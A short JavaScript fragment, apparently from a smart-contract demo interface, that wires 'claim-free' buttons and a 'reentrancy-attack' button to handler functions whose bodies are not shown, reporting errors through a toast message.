  document.querySelectorAll('.claim-free').forEach((b) => { b.onclick = () => claimFreeProduct().catch((e) => toast(e.message)); });
  $('reentrancy-attack').onclick = () => attackReentrancy().catch((e) => toast(e.message));
}
